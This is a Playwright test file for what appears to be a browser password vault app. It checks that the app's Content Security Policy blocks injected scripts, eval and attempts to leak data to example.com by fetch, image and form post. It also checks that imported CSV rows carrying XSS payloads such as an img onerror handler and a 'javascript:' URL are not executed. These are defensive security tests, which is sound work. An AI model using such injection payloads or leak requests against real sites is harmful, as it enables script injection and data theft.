import { createVault, expect, test } from "./helpers";

test.describe("CSP", () => {
  test.use({ strict: false });

  test("紛れ込んだスクリプト・eval・外部への送信を止める", async ({ page }) => {
    await createVault(page);
    const result = await page.evaluate(async () => {
      const blocked: string[] = [];
      document.addEventListener("securitypolicyviolation", (e) => blocked.push(e.effectiveDirective));
      const w = window as unknown as { injected?: boolean };

      const inline = document.createElement("script");
      inline.textContent = "window.injected = true";
      document.body.append(inline);

      const holder = document.createElement("div");
      holder.innerHTML = '<img src="data:," onerror="window.injected = true">';
      document.body.append(holder);

      // Playwright が実行している間は eval が許されるため、いったん手放してから試す
      await new Promise((r) => setTimeout(r, 50));
      let evalRan = false;
      try {
        evalRan = (0, eval)("true") as boolean;
      } catch {
        // 期待どおり
      }
      const outside = await fetch("https://example.com/?leak=1").then(
        () => "送れた",
        () => "止まった",
      );
      const image = new Image();
      image.src = "https://example.com/leak.png";
      const form = document.createElement("form");
      form.action = "https://example.com/";
      form.method = "post";
      document.body.append(form);
      form.submit();
      await new Promise((r) => setTimeout(r, 300));
      return { injected: w.injected ?? false, evalRan, outside, blocked: [...new Set(blocked)].sort() };
    });
    expect(result).toMatchObject({ injected: false, evalRan: false, outside: "止まった" });
    expect(result.blocked).toEqual(
      ["connect-src", "form-action", "img-src", "script-src", "script-src-attr", "script-src-elem"].sort(),
    );
    expect(page.url()).toBe("http://localhost:4173/");
  });
});

test("項目の内容を HTML として解釈しない", async ({ page }) => {
  await createVault(page);
  await page.getByRole("button", { name: "CSV や表から取り込む" }).click();
  const evil = '<img src=x onerror="window.injected=1">';
  await page
    .getByLabel(/Excel の表を/)
    .fill(`名前\tメモ\tURL\tタグ\n${evil}\t${evil}\tjavascript:alert(1)\t${evil}`);
  await page.getByRole("button", { name: "貼り付けた表を読み取る" }).click();
  await page.getByRole("button", { name: "1件を取り込む" }).click();
  await page.getByRole("button", { name: "閉じる" }).click();
  await page.locator("[data-item-row]").click();
  await expect(page.locator("#item-title")).toHaveText(evil);
  await expect(page.locator("main img")).toHaveCount(0);
  await expect(page.getByRole("link")).toHaveCount(0); // javascript: の URL には「開く」を出さない
  expect(await page.evaluate(() => "injected" in window)).toBe(false);
});

test("1,000件あっても、検索と表示がもたつかない", async ({ page }) => {
  await createVault(page);
  await page.getByRole("button", { name: "CSV や表から取り込む" }).click();
  const table = Array.from(
    { length: 1000 },
    (_, i) => `サイト ${i}\tuser${i}@example.jp\tpw${i}\thttps://s${i}.jp`,
  );
  await page.getByLabel(/Excel の表を/).fill(["名前\tユーザー名\tパスワード\tURL", ...table].join("\n"));
  await page.getByRole("button", { name: "貼り付けた表を読み取る" }).click();
  await page.getByRole("button", { name: "1000件を取り込む" }).click();
  await page.getByRole("button", { name: "閉じる" }).click();
  const rows = page.locator("[data-item-row]");
  await expect(rows).toHaveCount(1000);
  const search = page.getByLabel("項目を検索");
  for (const [query, count] of [
    ["サイト 99", 19],
    ["user500", 1],
    ["", 1000],
  ] as const) {
    const start = Date.now();
    await search.fill(query);
    await expect(rows).toHaveCount(count);
    expect(Date.now() - start, query).toBeLessThan(1500); // CI の遅い環境でも超えない目安
  }
});
